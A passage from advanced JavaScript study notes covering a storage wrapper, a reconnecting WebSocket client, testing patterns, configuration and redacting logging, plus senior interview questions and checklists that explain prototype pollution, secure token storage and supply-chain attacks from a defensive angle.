    const item = {
      value,
      timestamp: Date.now(),
      ttl: ttl ? ttl * 1000 : null, // ttl in seconds
    }
    try {
      this.#storage.setItem(this.#key(key), JSON.stringify(item))
      return true
    } catch (e) {
      if (e.name === 'QuotaExceededError') {
        this.#evictOldest()
        return this.set(key, value, ttl)
      }
      return false
    }
  }

  get(key) {
    try {
      const raw = this.#storage.getItem(this.#key(key))
      if (!raw) return null

      const item = JSON.parse(raw)

      // Check expiry
      if (item.ttl && Date.now() - item.timestamp > item.ttl) {
        this.remove(key)
        return null
      }

      return item.value
    } catch {
      return null
    }
  }

  remove(key) {
    this.#storage.removeItem(this.#key(key))
  }

  clear() {
    const keys = Object.keys(this.#storage).filter((k) => k.startsWith(this.#prefix))
    keys.forEach((k) => this.#storage.removeItem(k))
  }

  #evictOldest() {
    const items = Object.keys(this.#storage)
      .filter((k) => k.startsWith(this.#prefix))
      .map((k) => ({ key: k, data: JSON.parse(this.#storage.getItem(k)) }))
      .sort((a, b) => a.data.timestamp - b.data.timestamp)

    if (items.length) this.#storage.removeItem(items[0].key)
  }
}

// Usage — NEVER store sensitive data
const store = new StorageManager('myapp')
store.set('theme', 'dark')
store.set('session_hint', 'xyz', 3600) // expires in 1 hour
store.get('theme') // "dark"
```

---

## 38. WebSocket & Real-Time Communication

### WebSocket Implementation

```js
class RealtimeClient {
  #ws = null
  #url
  #reconnectAttempts = 0
  #maxReconnects = 5
  #handlers = new Map()
  #messageQueue = []
  #isConnected = false

  constructor(url) {
    this.#url = url
  }

  connect() {
    this.#ws = new WebSocket(this.#url)

    this.#ws.onopen = () => {
      console.log('WebSocket connected')
      this.#isConnected = true
      this.#reconnectAttempts = 0

      // Flush queued messages
      this.#messageQueue.forEach((msg) => this.send(msg.type, msg.data))
      this.#messageQueue = []

      this.#emit('connect', null)
    }

    this.#ws.onmessage = (event) => {
      try {
        const { type, data } = JSON.parse(event.data)
        this.#emit(type, data)
      } catch {
        console.error('Invalid message format')
      }
    }

    this.#ws.onclose = (event) => {
      this.#isConnected = false
      this.#emit('disconnect', { code: event.code, reason: event.reason })

      if (!event.wasClean && this.#reconnectAttempts < this.#maxReconnects) {
        const delay = Math.min(1000 * Math.pow(2, this.#reconnectAttempts), 30000)
        setTimeout(() => {
          this.#reconnectAttempts++
          this.connect()
        }, delay)
      }
    }

    this.#ws.onerror = (error) => {
      this.#emit('error', error)
    }
  }

  on(type, handler) {
    if (!this.#handlers.has(type)) this.#handlers.set(type, new Set())
    this.#handlers.get(type).add(handler)
    return () => this.#handlers.get(type).delete(handler) // unsubscribe
  }

  send(type, data) {
    if (!this.#isConnected) {
      this.#messageQueue.push({ type, data }) // queue for later
      return
    }
    this.#ws.send(JSON.stringify({ type, data }))
  }

  #emit(type, data) {
    this.#handlers.get(type)?.forEach((handler) => handler(data))
  }

  disconnect() {
    this.#maxReconnects = 0 // prevent auto-reconnect
    this.#ws?.close(1000, 'User disconnected')
  }
}

// Usage
const client = new RealtimeClient('wss://api.example.com/ws')

client.on('connect', () => console.log('Connected!'))
client.on('message', (data) => renderMessage(data))
client.on('userJoined', (user) => showJoinNotification(user))
client.on('disconnect', ({ code }) => showOfflineIndicator())

client.connect()
client.send('subscribe', { channel: 'notifications', userId: '123' })
```

---

## 39. Advanced Testing Patterns

### Test-Driven Development (TDD) Workflow

```js
// RED → GREEN → REFACTOR cycle

// STEP 1 — RED: Write failing test first
describe('Stack data structure', () => {
  test('push adds item to top', () => {
    const stack = new Stack()
    stack.push(1)
    stack.push(2)
    expect(stack.peek()).toBe(2) // fails — Stack not implemented yet
  })

  test('pop removes and returns top item', () => {
    const stack = new Stack()
    stack.push(1)
    stack.push(2)
    expect(stack.pop()).toBe(2)
    expect(stack.size()).toBe(1)
  })

  test('isEmpty returns true on empty stack', () => {
    const stack = new Stack()
    expect(stack.isEmpty()).toBe(true)
    stack.push(1)
    expect(stack.isEmpty()).toBe(false)
  })
})

// STEP 2 — GREEN: Minimal implementation to pass tests
class Stack {
  #items = []
  push(item) {
    this.#items.push(item)
  }
  pop() {
    return this.#items.pop()
  }
  peek() {
    return this.#items[this.#items.length - 1]
  }
  size() {
    return this.#items.length
  }
  isEmpty() {
    return this.#items.length === 0
  }
}

// STEP 3 — REFACTOR: Improve implementation while keeping tests green
```

### Integration Testing

```js
// Testing interactions between modules
describe('UserService + EmailService integration', () => {
  let userService
  let mockEmailService
  let mockDb

  beforeEach(() => {
    mockDb = {
      save: jest.fn().mockResolvedValue({ id: 1, name: 'Mohammad Abdul' }),
      findByEmail: jest.fn().mockResolvedValue(null),
    }
    mockEmailService = {
      sendWelcome: jest.fn().mockResolvedValue(true),
    }
    userService = new UserService(mockDb, mockEmailService)
  })

  test('register saves user and sends welcome email', async () => {
    const userData = { name: 'Mohammad Abdul', email: 'h@x.com', password: 'Test@1234' }

    const user = await userService.register(userData)

    expect(mockDb.save).toHaveBeenCalledWith(
      expect.objectContaining({ name: 'Mohammad Abdul', email: 'h@x.com' }),
    )
    expect(mockEmailService.sendWelcome).toHaveBeenCalledWith(
      expect.objectContaining({ email: 'h@x.com' }),
    )
    expect(user).toHaveProperty('id')
  })

  test('register throws if email already exists', async () => {
    mockDb.findByEmail.mockResolvedValue({ id: 1, email: 'h@x.com' })

    await expect(
      userService.register({ name: 'Mohammad Abdul', email: 'h@x.com', password: 'Test@1234' }),
    ).rejects.toThrow('Email already registered')

    expect(mockDb.save).not.toHaveBeenCalled()
    expect(mockEmailService.sendWelcome).not.toHaveBeenCalled()
  })
})
```

### Property-Based Testing

```js
// Test with hundreds of random inputs automatically
// Using fast-check library concepts

function add(a, b) {
  return a + b
}

// Instead of specific cases, test mathematical PROPERTIES
describe('add() properties', () => {
  // Commutativity: a + b === b + a
  test('is commutative', () => {
    for (let i = 0; i < 100; i++) {
      const a = Math.random() * 1000
      const b = Math.random() * 1000
      expect(add(a, b)).toBeCloseTo(add(b, a))
    }
  })

  // Identity: a + 0 === a
  test('has zero identity', () => {
    for (let i = 0; i < 100; i++) {
      const a = Math.random() * 1000
      expect(add(a, 0)).toBe(a)
    }
  })

  // Associativity: (a + b) + c === a + (b + c)
  test('is associative', () => {
    for (let i = 0; i < 100; i++) {
      const a = Math.floor(Math.random() * 1000)
      const b = Math.floor(Math.random() * 1000)
      const c = Math.floor(Math.random() * 1000)
      expect(add(add(a, b), c)).toBe(add(a, add(b, c)))
    }
  })
})
```

---

## 40. Deployment & Production Best Practices

### Environment Configuration

```js
// config.js — centralized, validated configuration
class Config {
  static #instance = null
  #config

  constructor() {
    this.#config = {
      env: process.env.NODE_ENV || 'development',
      apiUrl: process.env.API_URL,
      version: process.env.APP_VERSION || '1.0.0',
      featureFlags: {
        newDashboard: process.env.FEATURE_NEW_DASHBOARD === 'true',
        betaSignup: process.env.FEATURE_BETA_SIGNUP === 'true',
      },
    }

    this.#validate()
  }

  #validate() {
    const required = ['apiUrl']
    const missing = required.filter((key) => !this.#config[key])

    if (missing.length) {
      throw new Error(`Missing required environment variables: ${missing.join(', ')}`)
    }
  }

  static getInstance() {
    if (!Config.#instance) Config.#instance = new Config()
    return Config.#instance
  }

  get(key) {
    return this.#config[key]
  }
  isProduction() {
    return this.#config.env === 'production'
  }
  isDevelopment() {
    return this.#config.env === 'development'
  }
  isFeatureEnabled(flag) {
    return this.#config.featureFlags[flag] ?? false
  }
}

const config = Config.getInstance()
```

### Logging Strategy

```js
// Structured logging for production
class Logger {
  #level
  #levels = { debug: 0, info: 1, warn: 2, error: 3 }

  constructor(level = 'info') {
    this.#level = this.#levels[level] ?? 1
  }

  #shouldLog(level) {
    return this.#levels[level] >= this.#level
  }

  #format(level, message, context = {}) {
    return JSON.stringify({
      timestamp: new Date().toISOString(),
      level,
      message,
      ...context,
      // NEVER log: passwords, tokens, credit cards, SSNs
    })
  }

  #sanitize(data) {
    const sensitive = ['password', 'token', 'secret', 'creditCard', 'ssn', 'pin']
    if (typeof data !== 'object' || !data) return data

    const clean = { ...data }
    for (const key of Object.keys(clean)) {
      if (sensitive.some((s) => key.toLowerCase().includes(s))) {
        clean[key] = '[REDACTED]'
      }
    }
    return clean
  }

  debug(msg, ctx) {
    if (this.#shouldLog('debug')) console.debug(this.#format('debug', msg, this.#sanitize(ctx)))
  }
  info(msg, ctx) {
    if (this.#shouldLog('info')) console.info(this.#format('info', msg, this.#sanitize(ctx)))
  }
  warn(msg, ctx) {
    if (this.#shouldLog('warn')) console.warn(this.#format('warn', msg, this.#sanitize(ctx)))
  }
  error(msg, ctx) {
    if (this.#shouldLog('error')) console.error(this.#format('error', msg, this.#sanitize(ctx)))
  }
}

const logger = new Logger(process.env.LOG_LEVEL || 'info')

// ✅ Safe logging
logger.info('User logged in', { userId: '123', email: 'h@x.com' })
logger.error('Login failed', { userId: '123', password: 'mypassword' })
// logs: { ..., "password": "[REDACTED]" }
```

---

## 41. Final Senior-Level Interview Questions

### 🔹 JavaScript Internals

**Q28. Explain the difference between the Microtask Queue and the Macrotask Queue.**

> The **Microtask Queue** (also called Job Queue) holds callbacks from Promises (`.then`, `.catch`, `.finally`), `queueMicrotask()`, and `MutationObserver`. The **Macrotask Queue** (Task Queue) holds `setTimeout`, `setInterval`, I/O callbacks, and UI events. After every macrotask completes, the Event Loop **drains the entire Microtask Queue** before picking the next macrotask. This means if you queue microtasks from within microtasks, you can starve the macrotask queue entirely.

**Q29. What is a memory leak in JavaScript? Name 4 common causes.**

> A memory leak occurs when allocated memory is no longer needed but cannot be released by the garbage collector because a reference to it still exists. Common causes:
>
> 1. **Forgotten event listeners** — listeners added but never removed keep their scope alive
> 2. **Closures retaining large data** — inner functions holding unnecessary references to outer data
> 3. **Detached DOM nodes** — elements removed from DOM but still referenced in JS variables
> 4. **Unbounded caches** — Maps/objects that grow indefinitely (no eviction policy)
> 5. **setInterval without clearInterval** — callbacks keep running even after component unmount

**Q30. What is prototype pollution and how do you prevent it?**

> Prototype pollution is a vulnerability where an attacker injects properties into `Object.prototype` through user-controlled input (via keys like `__proto__`, `constructor`, `prototype`). Since all JS objects inherit from `Object.prototype`, polluting it affects every object in the application — potentially bypassing auth checks or causing crashes. Prevention: validate input keys against a blocklist, use `Object.create(null)` for dictionaries, use `Object.freeze(Object.prototype)`, use `hasOwnProperty` checks, avoid deep merge with unvalidated input.

---

### 🔹 Architecture & Patterns

**Q31. When would you use the Observer pattern over direct function calls?**

> The Observer pattern (pub/sub) is preferred when: (1) multiple parts of the system need to react to the same event without tight coupling, (2) you want to add/remove subscribers dynamically at runtime, (3) the publisher shouldn't know about its consumers, (4) cross-cutting concerns like logging/analytics should respond to business events without polluting business logic. Direct calls are simpler for 1:1 relationships or when decoupling isn't needed.

**Q32. Explain the difference between composition and inheritance. When should you prefer each?**

> **Inheritance** (is-a) creates parent-child class hierarchies — a `Dog` IS an `Animal`. It's good when there's a true hierarchical relationship and shared behavior is tightly related. Problems: tight coupling, fragile base class, deep hierarchies become unmaintainable. **Composition** (has-a) assembles behavior from small, focused units — a `Dog` HAS `Eater`, `Runner`, `Swimmer` behaviors. It's more flexible, easier to test, and avoids the Gorilla-Banana problem (you wanted a banana but got the entire gorilla and the jungle). _Prefer composition over inheritance_ in most cases — the SOLID principles and modern frameworks all lean this way.

---

### 🔹 Security

**Q33. What is the difference between authentication and authorization?**

> **Authentication** is verifying _who_ you are (login with username+password, JWT validation, OAuth). **Authorization** is verifying _what_ you're allowed to do (can this user access this resource, perform this action?). In code: authentication happens first (middleware validates the JWT/session), then authorization checks whether the authenticated user has the required role/permission for the specific resource. A logged-in user is authenticated; whether they can access `/admin` is authorization.

**Q34. Explain how you would implement secure token storage in a SPA.**

> The most secure approach is **httpOnly cookies** — the server sets `Set-Cookie: token=xxx; HttpOnly; Secure; SameSite=Strict`. httpOnly means JavaScript cannot access it (immune to XSS), Secure means only sent over HTTPS, SameSite=Strict prevents CSRF by not sending the cookie on cross-origin requests. Avoid localStorage/sessionStorage for auth tokens as they are accessible to any JavaScript on the page — a single XSS vulnerability exposes all tokens. The trade-off with cookies is they require CSRF protection for state-changing requests if SameSite is Lax instead of Strict.

**Q35. What is a Supply Chain Attack in the context of JavaScript?**

> A supply chain attack targets **npm packages** your application depends on. An attacker compromises a widely-used package (by maintainer account takeover, typosquatting, or malicious update) to inject malicious code that runs in millions of applications. Famous examples: event-stream (2018), node-ipc (2022). Defense: pin dependency versions (`package-lock.json`), use `npm audit` regularly, review package permissions, use Subresource Integrity (SRI) hashes for CDN scripts, consider tools like Snyk or Socket.dev, minimize dependencies.

---

## 42. Complete Senior Engineer Checklist

### Code Quality

```
✅ Functions do ONE thing (Single Responsibility)
✅ Functions are pure when possible (no hidden side effects)
✅ Error handling at every async boundary
✅ Custom error classes with meaningful messages
✅ No magic numbers — use named constants
✅ Immutable data where possible (Object.freeze, spread)
✅ Descriptive variable/function names
✅ JSDoc comments for public APIs
✅ No commented-out code in production
✅ No console.log in production (use proper logger)
```

### Performance

```
✅ Debounce/throttle all input handlers
✅ Lazy load non-critical code (dynamic import)
✅ Use DocumentFragment for bulk DOM updates
✅ Avoid layout thrashing (batch reads, then writes)
✅ Web Workers for CPU-intensive tasks
✅ Service Workers for offline support
✅ Image lazy loading with IntersectionObserver
✅ Memoize expensive pure functions
✅ Use WeakMap/WeakRef for cache to avoid leaks
✅ Monitor with Performance API
```

### Security

```
✅ Never innerHTML user input
✅ Validate ALL inputs (client + server)
✅ httpOnly cookies for auth tokens
✅ CSP headers configured
✅ CSRF protection on all mutations
✅ No secrets in frontend code
✅ Subresource Integrity on CDN scripts
✅ npm audit run in CI/CD
✅ Dependency updates tracked
✅ Rate limiting on sensitive endpoints
✅ Prototype pollution protection
✅ Sensitive data never logged
```

### Testing

```
✅ Unit tests for all pure functions
✅ Integration tests for critical flows
✅ Mocks for external dependencies
✅ Error paths tested (not just happy path)
✅ Security-focused tests (XSS inputs, boundary values)
✅ 80%+ code coverage target
✅ Tests run in CI before every merge
```

---

## Final Master Cheat Sheet

```
CLOSURES
  Backlink stored in [[Environment]]
  Use: private vars, factories, memoize, partial apply, curry

FUNCTIONAL PATTERNS
  partial(fn, ...args)  → fix some args
  curry(fn)            → f(a)(b)(c)
  compose(...fns)      → right to left
  pipe(...fns)         → left to right

SOLID PRINCIPLES
  S → one reason to change
  O → extend without modifying
  L → subclasses must honor parent contract
  I → small focused interfaces
  D → depend on abstractions, inject dependencies

ASYNC PATTERNS
  Promise.all()        → parallel, fail fast
  Promise.allSettled() → parallel, never fails
  Promise.race()       → first to settle
  Promise.any()        → first to succeed
  Generator function*  → lazy evaluation

SECURITY MUST-KNOWS
  XSS     → textContent, CSP, DOMPurify
  CSRF    → SameSite cookie, CSRF token
  IDOR    → verify ownership server-side
  Proto   → block __proto__ keys
  JWT     → httpOnly cookie, short TTL
  ReDoS   → avoid catastrophic regex patterns
  Crypto  → Web Crypto API, never Math.random for security

PERFORMANCE TOOLS
  Debounce             → wait for stop
  Throttle             → max rate
  RequestAnimationFrame → smooth animations
  DocumentFragment     → bulk DOM
  IntersectionObserver → lazy load
  Web Worker           → off-main-thread
  Dynamic import()     → code splitting

TESTING PYRAMID
  Unit (most)          → fast, isolated, mock everything
  Integration (some)   → test module boundaries
  E2E (few)            → critical user journeys only

MODERN JS (ES2020-2024)
  ?.     optional chaining
  ??     nullish coalescing
  ??=    nullish assignment
  #      private fields/methods
  structuredClone()
  Object.hasOwn()
  Array.at(-1)
  Top-level await
  Error.cause
```

---

_Complete JavaScript Advanced Notes — Parts 1 through 4_
_Course Content + Senior Software Engineering + Senior Cybersecurity Expert Additions_

_Topics: V8 Internals · Event Loop · Memory Leaks · XSS/CSRF/Prototype Pollution · JWT · Crypto API · Supply Chain · SOLID · Design Patterns · Closures · Currying · Composition · State Management · WebSocket · Service Workers · IndexedDB · TypeScript · Testing (TDD/Integration/Property) · Deployment · Production Logging_
